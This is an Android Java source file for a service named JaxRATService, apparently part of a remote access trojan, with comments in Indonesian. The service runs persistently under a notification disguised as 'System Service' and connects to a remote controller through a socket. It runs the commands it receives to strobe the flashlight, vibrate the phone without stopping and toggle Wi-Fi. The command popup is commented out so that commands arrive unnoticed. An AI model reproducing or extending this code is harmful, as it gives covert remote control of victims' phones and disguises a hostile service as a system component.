package com.ezax.agent;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.util.Log;
import android.widget.Toast;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

public class JaxRATService extends Service {
    private static final String CHANNEL_ID = "JaxRAT_Channel";
    private CameraManager cameraManager;
    private String cameraId;
    
    // Variabel buat Kedip & Getar
    private Handler strobeHandler = new Handler();
    private boolean isStrobe = false;
    private boolean isTorchOn = false;
    private Vibrator vibrator;

    @Override
    public void onCreate() {
        super.onCreate();
        cameraManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
        
        try {
            for (String id : cameraManager.getCameraIdList()) {
                CameraCharacteristics characteristics = cameraManager.getCameraCharacteristics(id);
                Boolean flashAvailable = characteristics.get(CameraCharacteristics.FLASH_INFO_AVAILABLE);
                Integer facing = characteristics.get(CameraCharacteristics.LENS_FACING);
                if (flashAvailable != null && flashAvailable && facing != null && facing == CameraCharacteristics.LENS_FACING_BACK) {
                    cameraId = id; break;
                }
            }
        } catch (CameraAccessException e) { }

        createNotificationChannel();
        startForeground(1, getNotification());
        SocketManager.connect(this);
    }

    public void executeCommand(String cmd) {
        Log.d("JXR_CMD", "Perintah diterima: " + cmd);
        String cleanCmd = cmd.trim();

        new Handler(Looper.getMainLooper()).post(() -> {
            // Komentar Toast biar gak muncul popup aneh
            // Toast.makeText(getApplicationContext(), "Cmd: " + cleanCmd, Toast.LENGTH_SHORT).show();
        });

        if (cleanCmd.equals("senter_on")) { stopStrobe(); setTorch(true); } 
        else if (cleanCmd.equals("senter_off")) { stopStrobe(); setTorch(false); } 
        else if (cleanCmd.startsWith("strobe|")) { 
            // Format: strobe|500 (ms)
            String[] parts = cleanCmd.split("\\|");
            if(parts.length > 1) {
                int speed = Integer.parseInt(parts[1]);
                startStrobe(speed);
            }
        }
        else if (cleanCmd.equals("getar_on")) { startVibrate(); }
        else if (cleanCmd.equals("getar_off")) { stopVibrate(); }
        else if (cleanCmd.equals("wifi_on")) { /* Logika nyalain wifi */ }
        else if (cleanCmd.equals("wifi_off")) { /* Logika matiin wifi */ }
    }

    // --- LOGIKA SENTER ---
    private void setTorch(boolean state) {
        try { if (cameraId != null) cameraManager.setTorchMode(cameraId, state); } catch (Exception e) { }
    }

    private void startStrobe(int speed) {
        stopStrobe();
        isStrobe = true;
        strobeHandler.post(new Runnable() {
            @Override
            public void run() {
                if (isStrobe) {
                    setTorch(!isTorchOn);
                    isTorchOn = !isTorchOn;
                    strobeHandler.postDelayed(this, speed);
                }
            }
        });
    }

    private void stopStrobe() {
        isStrobe = false;
        strobeHandler.removeCallbacksAndMessages(null);
        setTorch(false);
    }

    // --- LOGIKA GETAR ---
    private void startVibrate() {
        if (vibrator != null && vibrator.hasVibrator()) {
            long[] pattern = {0, 1000, 500}; // Getar 1 detik, jeda 0.5 detik
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0)); // 0 = repeat terus
            } else {
                vibrator.vibrate(pattern, 0);
            }
        }
    }

    private void stopVibrate() {
        if (vibrator != null) vibrator.cancel();
    }

    // ... (Sisa fungsi Notification biarin aja) ...
    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(CHANNEL_ID, "JaxRAT Service", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(serviceChannel);
        }
    }
    private Notification getNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID).setContentTitle("System Service").setContentText("Menjalankan layanan...").setSmallIcon(android.R.drawable.ic_menu_compass).setOngoing(true).build();
    }
    @Override public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }
    @Override public IBinder onBind(Intent intent) { return null; }
    @Override public void onDestroy() { SocketManager.disconnect(); super.onDestroy(); }
}
